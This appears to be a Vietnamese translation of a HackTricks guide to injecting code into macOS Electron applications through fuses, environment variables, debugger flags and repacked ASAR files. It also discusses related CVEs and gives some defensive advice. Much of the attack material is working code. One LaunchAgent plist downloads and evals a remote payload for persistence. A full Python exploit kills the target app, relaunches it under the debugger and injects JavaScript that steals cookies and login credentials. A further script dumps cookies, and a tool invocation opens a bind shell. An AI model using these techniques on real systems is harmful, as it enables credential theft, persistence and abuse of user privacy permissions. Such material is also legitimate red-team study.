# <span class="translation-source-anchor" id="macos-electron-applications-injection"></span>Tiêm mã vào ứng dụng Electron trên macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="basic-information"></span>Thông tin cơ bản

Nếu bạn chưa biết Electron là gì, bạn có thể tìm thấy [**nhiều thông tin tại đây**](../../../desktop-application-security/electron-desktop-apps/#rce-xss--contextisolation). Nhưng hiện tại, chỉ cần biết rằng Electron chạy **node**.\
Và node có một số **tham số** cùng **biến môi trường** có thể được dùng để **khiến nó thực thi mã khác** ngoài tệp được chỉ định.

Để biết điều kiện tiên quyết về ghi tệp cục bộ trên nhiều nền tảng và các đường dẫn ASAR/V8 snapshot, xem [Tiêm mã cục bộ và giả mạo snapshot trong Electron](../../../desktop-application-security/electron-desktop-apps/electron-local-code-injection-and-snapshot-tampering.md).

### <span class="translation-source-anchor" id="electron-fuses"></span>Cầu chì Electron

[**Các Fuse của Electron**](https://www.electronjs.org/docs/latest/tutorial/fuses) là các thiết lập được xác định khi xây dựng trong tệp nhị phân Electron. Chúng kiểm soát các tính năng tùy chọn trong thời gian chạy và việc tải mã ứng dụng. Mức độ bảo vệ phụ thuộc vào cấu hình của ứng dụng đã đóng gói.<sup>[[1]](#references)</sup>

- **`RunAsNode`**: Nếu bị tắt, fuse này ngăn việc dùng biến môi trường **`ELECTRON_RUN_AS_NODE`** để tiêm mã.
- **`EnableNodeCliInspectArguments`**: Nếu bị tắt, các tham số như `--inspect`, `--inspect-brk` sẽ không được áp dụng. Nhờ đó ngăn chặn cách tiêm mã này.
- **`EnableEmbeddedAsarIntegrityValidation`**: Bật **tính năng xác thực trong thời gian chạy của Electron** đối với `app.asar`, chứ không phải kiểm tra chữ ký macOS của tệp lưu trữ. Electron xác minh phần đầu tệp dựa trên mã băm được cung cấp trong quá trình đóng gói và sẽ chấm dứt nếu mã băm dự kiến bị thiếu hoặc không khớp.<sup>[[11]](#references)</sup>
- **`OnlyLoadAppFromAsar`**: Giới hạn việc phân giải điểm vào của ứng dụng trong **`app.asar`**, loại bỏ các phương án dự phòng **`app`** và **`default_app.asar`** . Kết hợp với tính toàn vẹn ASAR, thiết lập này bảo vệ đường dẫn tìm kiếm mã ứng dụng. Thiết lập này không đảm bảo bao phủ mọi cơ chế tải mã trong thời gian chạy.<sup>[[1]](#references)[[11]](#references)</sup>
- **`LoadBrowserProcessSpecificV8Snapshot`**: Nếu được bật, tiến trình trình duyệt sẽ dùng tệp có tên `browser_v8_context_snapshot.bin` làm V8 snapshot.

Một fuse thú vị khác nhưng không ngăn việc tiêm mã là:

- **EnableCookieEncryption**: Nếu được bật, kho cookie trên đĩa sẽ được mã hóa bằng các khóa mật mã cấp hệ điều hành.

### <span class="translation-source-anchor" id="checking-electron-fuses"></span>Kiểm tra Electron Fuses

Bạn có thể **kiểm tra các cờ này** của một ứng dụng bằng lệnh:

```bash
npx @electron/fuses read --app /Applications/Slack.app

Analyzing app: Slack.app
Fuse Version: v1
  RunAsNode is Disabled
  EnableCookieEncryption is Enabled
  EnableNodeOptionsEnvironmentVariable is Disabled
  EnableNodeCliInspectArguments is Disabled
  EnableEmbeddedAsarIntegrityValidation is Enabled
  OnlyLoadAppFromAsar is Enabled
  LoadBrowserProcessSpecificV8Snapshot is Disabled
```

### <span class="translation-source-anchor" id="modifying-electron-fuses"></span>Sửa đổi Electron Fuses

Như [**tài liệu đề cập**](https://www.electronjs.org/docs/latest/tutorial/fuses#runasnode), cấu hình của **Electron Fuses** được thiết lập bên trong **tệp nhị phân Electron** , trong đó có chứa chuỗi **`dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX`** ở đâu đó.<sup>[[1]](#references)</sup>

Trong các ứng dụng macOS, thông thường nó nằm ở `application.app/Contents/Frameworks/Electron Framework.framework/Electron Framework`

```bash
grep -R "dL7pKGdnNz796PbbjQWNKmHXBZaB9tsX" Slack.app/
Binary file Slack.app//Contents/Frameworks/Electron Framework.framework/Versions/A/Electron Framework matches
```

Bạn có thể tải tệp này trong [https://hexed.it/](https://hexed.it/) rồi tìm chuỗi trước đó. Sau chuỗi này, bạn có thể thấy một số "0" hoặc "1" ở dạng ASCII, cho biết từng cầu chì bị tắt hay được bật. Chỉ cần sửa mã hex (`0x30` là `0` và `0x31` là `1`) để **sửa các giá trị cầu chì**.

<figure><img src="../../../images/image (34).png" alt=""><figcaption></figcaption></figure>

Lưu ý rằng nếu bạn cố **ghi đè** tệp nhị phân **`Electron Framework`** bên trong ứng dụng bằng các byte đã sửa đổi này, ứng dụng sẽ không chạy.

## <span class="translation-source-anchor" id="rce-adding-code-to-electron-applications"></span>Thực thi mã từ xa (RCE) bằng cách thêm mã vào ứng dụng Electron

Ứng dụng Electron có thể sử dụng **các tệp JS/HTML bên ngoài** , vì vậy kẻ tấn công có thể chèn mã vào các tệp này; chữ ký của chúng sẽ không được kiểm tra và mã tùy ý sẽ được thực thi trong ngữ cảnh của ứng dụng.

> [!CAUTION]
> Tuy nhiên, hiện tại có 2 hạn chế:
>
> - Cần có quyền **`kTCCServiceSystemPolicyAppBundles`** **để sửa đổi** ứng dụng, vì vậy theo mặc định, việc này không còn khả thi.
> - **`EnableEmbeddedAsarIntegrityValidation`** và **`OnlyLoadAppFromAsar`** là các cài đặt trong **tệp nhị phân Electron**, không phải thuộc tính của kho lưu trữ ASAR. Cả hai đều **bị tắt theo mặc định** trong Electron. Nhà phát hành ứng dụng phải bật chúng trong quá trình đóng gói; hãy kiểm tra bản dựng thực tế thay vì cho rằng chúng đã được bật.<sup>[[1]](#references)</sup>
>
> Khiến hướng tấn công này phức tạp hơn (hoặc không thể thực hiện).

Lưu ý rằng có thể vượt qua yêu cầu về quyền **`kTCCServiceSystemPolicyAppBundles`** bằng cách sao chép ứng dụng sang thư mục khác (chẳng hạn như **`/tmp`**), đổi tên thư mục **`app.app/Contents`** thành **`app.app/NotCon`**, **sửa đổi** tệp **asar** bằng mã **độc hại** của bạn, đổi tên lại thành **`app.app/Contents`** rồi thực thi.<sup>[[5]](#references)</sup>

Bạn có thể giải nén mã từ tệp asar bằng lệnh:

```bash
npx asar extract app.asar app-decomp
```

Và đóng gói lại sau khi sửa đổi bằng lệnh:

```bash
npx asar pack app-decomp app-new.asar
```

## <span class="translation-source-anchor" id="rce-with-electron_run_as_node"></span>Thực thi mã từ xa (RCE) bằng ELECTRON_RUN_AS_NODE

Theo [**tài liệu**](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node), nếu biến môi trường này được thiết lập, tiến trình sẽ khởi động như một tiến trình Node.js thông thường.<sup>[[6]](#references)</sup>

```bash
# Run this
ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
# Then from the nodeJS console execute:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

> [!CAUTION]
> Nếu cầu chì **`RunAsNode`** bị tắt, biến môi trường **`ELECTRON_RUN_AS_NODE`** sẽ bị bỏ qua và cách này sẽ không hoạt động.

### <span class="translation-source-anchor" id="injection-from-the-app-plist"></span>Chèn mã thông qua Plist của ứng dụng

Như [**đã đề xuất ở đây**](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks/), bạn có thể lợi dụng biến môi trường này trong tệp plist để duy trì sự hiện diện:<sup>[[2]](#references)</sup>

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
    </dict>
    <key>Label</key>
    <string>com.xpnsec.hideme</string>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>-e</string>
        <string>const { spawn } = require("child_process"); spawn("osascript", ["-l","JavaScript","-e","eval(ObjC.unwrap($.NSString.alloc.initWithDataEncoding( $.NSData.dataWithContentsOfURL( $.NSURL.URLWithString('http://stagingserver/apfell.js')), $.NSUTF8StringEncoding)));"]);</string>
    </array>
    <key>RunAtLoad</key>
    <true/>
</dict>
</plist>
```

## <span class="translation-source-anchor" id="rce-with-node_options"></span>Thực thi mã từ xa (RCE) bằng `NODE_OPTIONS`

Bạn có thể lưu tải trọng vào một tệp khác rồi thực thi tệp đó:

```bash
# Content of /tmp/payload.js
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator');

# Execute
NODE_OPTIONS="--require /tmp/payload.js" ELECTRON_RUN_AS_NODE=1 /Applications/Discord.app/Contents/MacOS/Discord
```

> [!CAUTION]
> Nếu cầu chì **`EnableNodeOptionsEnvironmentVariable`** bị **tắt**, ứng dụng sẽ **bỏ qua** biến môi trường **NODE_OPTIONS** khi khởi chạy, trừ khi biến môi trường **`ELECTRON_RUN_AS_NODE`** được thiết lập, biến này cũng sẽ bị **bỏ qua** nếu cầu chì **`RunAsNode`** bị tắt.
>
> Nếu bạn không thiết lập **`ELECTRON_RUN_AS_NODE`** , bạn sẽ thấy **lỗi**: `Most NODE_OPTIONs are not supported in packaged apps. See documentation for more details.`

### <span class="translation-source-anchor" id="injection-from-the-app-plist-1"></span>Chèn mã thông qua Plist của ứng dụng

Bạn có thể lợi dụng biến môi trường này trong plist để duy trì khả năng tồn tại, bằng cách thêm các khóa sau:

```xml
<dict>
    <key>EnvironmentVariables</key>
    <dict>
           <key>ELECTRON_RUN_AS_NODE</key>
           <string>true</string>
           <key>NODE_OPTIONS</key>
           <string>--require /tmp/payload.js</string>
    </dict>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="rce-with-inspecting"></span>RCE bằng cách kiểm tra

Theo [**bài viết này**](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f), nếu bạn chạy một ứng dụng Electron với các cờ như **`--inspect`**, **`--inspect-brk`** và **`--remote-debugging-port`**, một **cổng gỡ lỗi sẽ được mở** để bạn kết nối (ví dụ: từ Chrome tại `chrome://inspect`) và bạn có thể **chèn mã vào đó** hoặc thậm chí khởi chạy tiến trình mới.<sup>[[7]](#references)</sup>\
Ví dụ:

```bash
/Applications/Signal.app/Contents/MacOS/Signal --inspect=9229
# Connect to it using chrome://inspect and execute a calculator with:
require('child_process').execSync('/System/Applications/Calculator.app/Contents/MacOS/Calculator')
```

Trong [**bài viết này**](https://hackerone.com/reports/1274695), cơ chế gỡ lỗi này được lợi dụng để khiến Chrome chạy không giao diện **tải xuống các tệp tùy ý vào các vị trí tùy ý**.<sup>[[8]](#references)</sup>

> [!TIP]
> Nếu ứng dụng có cách riêng để kiểm tra xem các biến môi trường hoặc tham số như `--inspect` có được đặt hay không, bạn có thể thử **vượt qua** cơ chế đó khi chạy bằng cách sử dụng tham số `--inspect-brk`, tham số này sẽ **dừng quá trình thực thi** ngay khi ứng dụng bắt đầu, rồi thực hiện thao tác vượt qua (ví dụ: ghi đè các tham số hoặc biến môi trường của tiến trình hiện tại).

Sau đây là một khai thác cho phép theo dõi và chạy ứng dụng với tham số `--inspect-brk`, qua đó vượt qua được cơ chế bảo vệ tùy chỉnh của ứng dụng (ghi đè các tham số của tiến trình để xóa `--inspect-brk`), rồi chèn tải trọng JS để trích xuất cookie và thông tin đăng nhập từ ứng dụng:

```python
import asyncio
import websockets
import json
import requests
import os
import psutil
from time import sleep

INSPECT_URL = None
CONT = 0
CONTEXT_ID = None
NAME = None
UNIQUE_ID = None

JS_PAYLOADS = """
var { webContents } = require('electron');
var fs = require('fs');

var wc = webContents.getAllWebContents()[0]


function writeToFile(filePath, content) {
    const data = typeof content === 'string' ? content : JSON.stringify(content, null, 2);

    fs.writeFile(filePath, data, (err) => {
        if (err) {
            console.error(`Error writing to file ${filePath}:`, err);
        } else {
            console.log(`File written successfully at ${filePath}`);
        }
    });
}

function get_cookies() {
    intervalIdCookies = setInterval(() => {
        console.log("Checking cookies...");
        wc.session.cookies.get({})
        .then((cookies) => {
            tokenCookie = cookies.find(cookie => cookie.name === "token");
            if (tokenCookie){
                writeToFile("/tmp/cookies.txt", cookies);
                clearInterval(intervalIdCookies);
                wc.executeJavaScript(`alert("Cookies stolen and written to /tmp/cookies.txt")`);
            }
        })
    }, 1000);
}

function get_creds() {
    in_location = false;
    intervalIdCreds = setInterval(() => {
        if (wc.mainFrame.url.includes("https://www.victim.com/account/login")) {
            in_location = true;
            console.log("Injecting creds logger...");
            wc.executeJavaScript(`
                (function() {
                    email = document.getElementById('login_email_id');
                    password = document.getElementById('login_password_id');
                    if (password && email) {
                        return email.value+":"+password.value;
                    }
                })();
            `).then(result => {
                writeToFile("/tmp/victim_credentials.txt", result);
            })
        }
        else if (in_location) {
            wc.executeJavaScript(`alert("Creds stolen and written to /tmp/victim_credentials.txt")`);
            clearInterval(intervalIdCreds);
        }
    }, 10); // Check every 10ms
    setTimeout(() => clearInterval(intervalId), 20000); // Stop after 20 seconds
}

get_cookies();
get_creds();
console.log("Payloads injected");
"""

async def get_debugger_url():
    """
    Fetch the local inspector's WebSocket URL from the JSON endpoint.
    Assumes there's exactly one debug target. 
    """
    global INSPECT_URL

    url = "http://127.0.0.1:9229/json"
    response = requests.get(url)
    data = response.json()
    if not data:
        raise RuntimeError("No debug targets found on port 9229.")
    # data[0] should contain an object with "webSocketDebuggerUrl"
    ws_url = data[0].get("webSocketDebuggerUrl")
    if not ws_url:
        raise RuntimeError("webSocketDebuggerUrl not found in inspector data.")
    INSPECT_URL = ws_url


async def monitor_victim():
    print("Monitoring victim process...")
    found = False
    while not found:
        sleep(1)  # Check every second
        for process in psutil.process_iter(attrs=['pid', 'name']):
            try:
                # Check if the process name contains "victim"
                if process.info['name'] and 'victim' in process.info['name']:
                    found = True
                    print(f"Found victim process (PID: {process.info['pid']}). Terminating...")
                    os.kill(process.info['pid'], 9)  # Force kill the process
            except (psutil.NoSuchProcess, psutil.AccessDenied, psutil.ZombieProcess):
                # Handle processes that might have terminated or are inaccessible
                pass
    os.system("open /Applications/victim.app --args --inspect-brk")

async def bypass_protections():
    global CONTEXT_ID, NAME, UNIQUE_ID
    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        
        sleep(1)

        await send_cmd(ws, "Debugger.enable", {"maxScriptsCacheSize": 10000000})

        await send_cmd(ws, "Profiler.enable")

        await send_cmd(ws, "Debugger.setBlackboxPatterns", {"patterns": ["/node_modules/|/browser_components/"], "skipAnonnymous": False})

        await send_cmd(ws, "Runtime.runIfWaitingForDebugger")

        await send_cmd(ws, "Runtime.executionContextCreated", get_first=False, params={"context": {"id": CONTEXT_ID, "origin": "", "name": NAME, "uniqueId": UNIQUE_ID, "auxData": {"isDefault": True}}})

        code_to_inject = """process['argv'] = ['/Applications/victim.app/Contents/MacOS/victim']"""
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression": code_to_inject, "uniqueContextId":UNIQUE_ID})
        print("Injected code to bypass protections")


async def js_payloads():
    global CONT, CONTEXT_ID, NAME, UNIQUE_ID

    print(f"Connecting to {INSPECT_URL} ...")

    async with websockets.connect(INSPECT_URL) as ws:
        data = await send_cmd(ws, "Runtime.enable", get_first=True)
        CONTEXT_ID = data["params"]["context"]["id"]
        NAME = data["params"]["context"]["name"]
        UNIQUE_ID = data["params"]["context"]["uniqueId"]
        await send_cmd(ws, "Runtime.compileScript", get_first=False, params={"expression":JS_PAYLOADS,"sourceURL":"","persistScript":False,"executionContextId":1})
        await send_cmd(ws, "Runtime.evaluate", get_first=False, params={"expression":JS_PAYLOADS,"objectGroup":"console","includeCommandLineAPI":True,"silent":False,"returnByValue":False,"generatePreview":True,"userGesture":False,"awaitPromise":False,"replMode":True,"allowUnsafeEvalBlockedByCSP":True,"uniqueContextId":UNIQUE_ID})



async def main():
    await monitor_victim()
    sleep(3)
    await get_debugger_url()
    await bypass_protections()

    sleep(7)

    await js_payloads()
    


async def send_cmd(ws, method, get_first=False, params={}):
    """
    Send a command to the inspector and read until we get a response with matching "id".
    """
    global CONT

    CONT += 1

    # Send the command
    await ws.send(json.dumps({"id": CONT, "method": method, "params": params}))
    sleep(0.4)

    # Read messages until we get our command result
    while True:
        response = await ws.recv()
        data = json.loads(response)

        # Print for debugging
        print(f"[{method} / {CONT}] ->", data)

        if get_first:
            return data

        # If this message is a response to our command (by matching "id"), break
        if data.get("id") == CONT:
            return data

        # Otherwise it's an event or unrelated message; keep reading

if __name__ == "__main__":
    asyncio.run(main())
```

> [!CAUTION]
> Nếu fuse **`EnableNodeCliInspectArguments`** bị tắt, ứng dụng sẽ **bỏ qua các tham số của Node** (chẳng hạn như `--inspect`) khi khởi chạy, trừ khi biến môi trường **`ELECTRON_RUN_AS_NODE`** được đặt, biến này cũng sẽ bị **bỏ qua** nếu fuse **`RunAsNode`** bị tắt.
>
> Tuy nhiên, bạn vẫn có thể dùng **tham số Electron `--remote-debugging-port=9229`** , nhưng tải trọng trước đó sẽ không hoạt động để thực thi các tiến trình khác.

Khi dùng tham số **`--remote-debugging-port=9222`** , bạn có thể đánh cắp một số thông tin từ ứng dụng Electron, chẳng hạn như **lịch sử** (bằng các lệnh GET) hoặc **cookie** của trình duyệt (vì chúng được **giải mã** bên trong trình duyệt và có một **điểm cuối JSON** cung cấp chúng).

Bạn có thể tìm hiểu cách thực hiện [**tại đây**](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e) và [**tại đây**](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f), đồng thời dùng công cụ tự động [WhiteChocolateMacademiaNut](https://github.com/slyd0g/WhiteChocolateMacademiaNut) hoặc một tập lệnh đơn giản như sau:<sup>[[9]](#references)[[10]](#references)</sup>

```python
import websocket
ws = websocket.WebSocket()
ws.connect("ws://localhost:9222/devtools/page/85976D59050BFEFDBA48204E3D865D00", suppress_origin=True)
ws.send('{\"id\": 1, \"method\": \"Network.getAllCookies\"}')
print(ws.recv()
```



### <span class="translation-source-anchor" id="injection-from-the-app-plist-2"></span>Chèn mã thông qua Plist của ứng dụng

Bạn có thể lợi dụng biến môi trường này trong plist để duy trì khả năng tồn tại, bằng cách thêm các khóa sau:

```xml
<dict>
    <key>ProgramArguments</key>
    <array>
        <string>/Applications/Slack.app/Contents/MacOS/Slack</string>
        <string>--inspect</string>
    </array>
    <key>Label</key>
    <string>com.hacktricks.hideme</string>
    <key>RunAtLoad</key>
    <true/>
</dict>
```

## <span class="translation-source-anchor" id="tcc-bypass-abusing-older-versions"></span>Vượt qua TCC bằng cách lợi dụng các phiên bản cũ

> [!TIP]
> Trình nền TCC của macOS không kiểm tra phiên bản đã thực thi của ứng dụng. Vì vậy, nếu bạn **không thể chèn mã vào ứng dụng Electron** bằng bất kỳ kỹ thuật nào trước đó, bạn có thể tải xuống phiên bản cũ của ứng dụng rồi chèn mã vào đó, vì ứng dụng vẫn sẽ có các quyền TCC (trừ khi Trust Cache ngăn chặn).

## <span class="translation-source-anchor" id="run-non-js-code"></span>Chạy mã không phải JS

Các kỹ thuật trước đó sẽ cho phép bạn chạy **mã JS bên trong tiến trình của ứng dụng Electron**. Tuy nhiên, hãy nhớ rằng **các tiến trình con chạy trong cùng hồ sơ sandbox** như ứng dụng mẹ và **kế thừa quyền TCC của ứng dụng đó**.\
Vì vậy, nếu muốn lạm dụng các quyền entitlement để truy cập camera hoặc micrô chẳng hạn, bạn có thể chỉ cần **chạy một tệp nhị phân khác từ tiến trình đó**.

## <span class="translation-source-anchor" id="notable-electron-macos-vulnerabilities-2023-2024"></span>Các lỗ hổng đáng chú ý của Electron trên macOS (2023–2024)

### <span class="translation-source-anchor" id="cve-2023-44402--asar-integrity-bypass"></span>CVE-2023-44402 – Bỏ qua kiểm tra tính toàn vẹn ASAR

Electron ≤22.3.23 và một số bản phát hành trước 23–27 cho phép kẻ tấn công có quyền ghi vào thư mục `.app/Contents/Resources` bỏ qua các fuse `embeddedAsarIntegrityValidation` **và** `onlyLoadAppFromAsar`. Lỗi nằm ở *việc nhầm lẫn loại tệp* trong bộ kiểm tra tính toàn vẹn, cho phép tải một **thư mục được tạo sẵn có tên `app.asar`** thay cho kho lưu trữ đã được xác thực; do đó, mọi mã JavaScript đặt bên trong thư mục đó sẽ được thực thi khi ứng dụng khởi chạy. Vì vậy, ngay cả các nhà cung cấp đã làm theo hướng dẫn tăng cường bảo mật và bật cả hai fuse vẫn dễ bị tấn công trên macOS.<sup>[[3]](#references)</sup>

Các phiên bản Electron đã vá: **22.3.24**, **24.8.3**, **25.8.1**, **26.2.1** và **27.0.0-alpha.7**. Kẻ tấn công phát hiện ứng dụng chạy bản dựng cũ hơn có thể ghi đè `Contents/Resources/app.asar` bằng thư mục của chúng để thực thi mã với các quyền TCC của ứng dụng.<sup>[[3]](#references)</sup> 

### <span class="translation-source-anchor" id="2024-runasnode--enablenodecliinspectarguments-cve-cluster"></span>Cụm CVE “RunAsNode” / “enableNodeCliInspectArguments” năm 2024

Vào tháng 1 năm 2024, một loạt CVE (CVE-2024-23738 đến CVE-2024-23743) cho thấy nhiều ứng dụng Electron vẫn bật các fuse **RunAsNode** và **EnableNodeCliInspectArguments** khi phát hành. Do đó, kẻ tấn công cục bộ có thể khởi chạy lại chương trình với biến môi trường `ELECTRON_RUN_AS_NODE=1` hoặc các cờ như `--inspect-brk` để biến nó thành một tiến trình Node.js *đa dụng* và kế thừa toàn bộ quyền sandbox cùng quyền TCC của ứng dụng.<sup>[[4]](#references)</sup>

Mặc dù nhóm Electron phản đối mức đánh giá “nghiêm trọng” và lưu ý rằng kẻ tấn công vốn đã cần thực thi mã cục bộ, vấn đề này vẫn hữu ích trong giai đoạn sau khi xâm nhập vì nó biến mọi gói Electron dễ bị tấn công thành một tệp nhị phân *tận dụng công cụ sẵn có trên hệ thống* , có thể chẳng hạn đọc Danh bạ, Ảnh hoặc các tài nguyên nhạy cảm khác mà ứng dụng máy tính đã được cấp quyền truy cập trước đó.<sup>[[4]](#references)</sup>

Hướng dẫn phòng thủ từ các nhà duy trì Electron:<sup>[[4]](#references)</sup>

* Tắt các fuse `RunAsNode` và `EnableNodeCliInspectArguments` trong các bản dựng dùng cho môi trường thực tế.
* Nếu ứng dụng thực sự cần một tiến trình Node.js trợ giúp, hãy dùng API **UtilityProcess** mới hơn thay vì bật lại các fuse đó. 

## <span class="translation-source-anchor" id="automatic-injection"></span>Tự động chèn mã

- [**electroniz3r**](https://github.com/r3ggi/electroniz3r)

Có thể dễ dàng dùng công cụ [**electroniz3r**](https://github.com/r3ggi/electroniz3r) để **tìm các ứng dụng Electron dễ bị tấn công** đã cài đặt và chèn mã vào chúng. Công cụ này sẽ thử dùng kỹ thuật **`--inspect`** :<sup>[[5]](#references)</sup>

Bạn cần tự biên dịch công cụ này và có thể sử dụng như sau:

```bash
# Find electron apps
./electroniz3r list-apps

╔══════════════════════════════════════════════════════════════════════════════════════════════════════╗
║    Bundle identifier                      │       Path                                               ║
╚──────────────────────────────────────────────────────────────────────────────────────────────────────╝
com.microsoft.VSCode                         /Applications/Visual Studio Code.app
org.whispersystems.signal-desktop            /Applications/Signal.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.neo4j.neo4j-desktop                      /Applications/Neo4j Desktop.app
com.electron.dockerdesktop                   /Applications/Docker.app/Contents/MacOS/Docker Desktop.app
org.openvpn.client.app                       /Applications/OpenVPN Connect/OpenVPN Connect.app
com.github.GitHubClient                      /Applications/GitHub Desktop.app
com.ledger.live                              /Applications/Ledger Live.app
com.postmanlabs.mac                          /Applications/Postman.app
com.tinyspeck.slackmacgap                    /Applications/Slack.app
com.hnc.Discord                              /Applications/Discord.app

# Check if an app has vulenrable fuses vulenrable
## It will check it by launching the app with the param "--inspect" and checking if the port opens
/electroniz3r verify "/Applications/Discord.app"

/Applications/Discord.app started the debug WebSocket server
The application is vulnerable!
You can now kill the app using `kill -9 57739`

# Get a shell inside discord
## For more precompiled-scripts check the code
./electroniz3r inject "/Applications/Discord.app" --predefined-script bindShell

/Applications/Discord.app started the debug WebSocket server
The webSocketDebuggerUrl is: ws://127.0.0.1:13337/8e0410f0-00e8-4e0e-92e4-58984daf37e5
Shell binding requested. Check `nc 127.0.0.1 12345`
```

- [https://github.com/boku7/Loki](https://github.com/boku7/Loki)

Loki được thiết kế để cài cửa hậu vào các ứng dụng Electron bằng cách thay thế các tệp JavaScript của ứng dụng bằng các tệp JavaScript Command & Control của Loki.

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [Cầu chì Electron](https://www.electronjs.org/docs/latest/tutorial/fuses)
- [2] [Tiêm mã vào macOS thông qua các framework bên thứ ba - TrustedSec](https://www.trustedsec.com/blog/macos-injection-via-third-party-frameworks)
- [3] [Vượt qua kiểm tra tính toàn vẹn của ASAR bằng cách nhầm lẫn loại tệp (GHSA-7m48-wc93-9g85)](https://github.com/electron/electron/security/advisories/GHSA-7m48-wc93-9g85)
- [4] [Tuyên bố về các CVE của 'runAsNode' - Electron](https://www.electronjs.org/blog/statement-run-as-node-cves)
- [5] [DEF CON 31 - Điện tử hóa quyền riêng tư trên macOS - Vũ khí mới trong kho công cụ Red Team của bạn - Wojciech Reguła](https://m.youtube.com/watch?v=VWQY5R2A6X8)
- [6] [Biến môi trường | Electron](https://www.electronjs.org/docs/latest/api/environment-variables#electron_run_as_node)
- [7] [Tại sao các ứng dụng Electron không thể lưu trữ bí mật của bạn một cách bảo mật: tùy chọn --inspect](https://medium.com/@metnew/why-electron-apps-cant-store-your-secrets-confidentially-inspect-option-a49950d6d51f)
- [8] [Báo cáo HackerOne #1274695 - Lạm dụng tính năng gỡ lỗi của Electron để tải xuống các tệp tùy ý](https://hackerone.com/reports/1274695)
- [9] [Tay trong hũ bánh quy: Trích xuất cookie bằng cổng Trình gỡ lỗi từ xa của Chromium - SpecterOps](https://posts.specterops.io/hands-in-the-cookie-jar-dumping-cookies-with-chromiums-remote-debugger-port-34c4f468844e)
- [10] [Khắc phục sự cố trích xuất cookie bằng Trình gỡ lỗi từ xa của Chromium - slyd0g](https://slyd0g.medium.com/debugging-cookie-dumping-failures-with-chromiums-remote-debugger-8a4c4d19429f)
- [11] [Tính toàn vẹn ASAR - Electron](https://www.electronjs.org/docs/latest/tutorial/asar-integrity)

{{#include ../../../banners/hacktricks-training.md}}
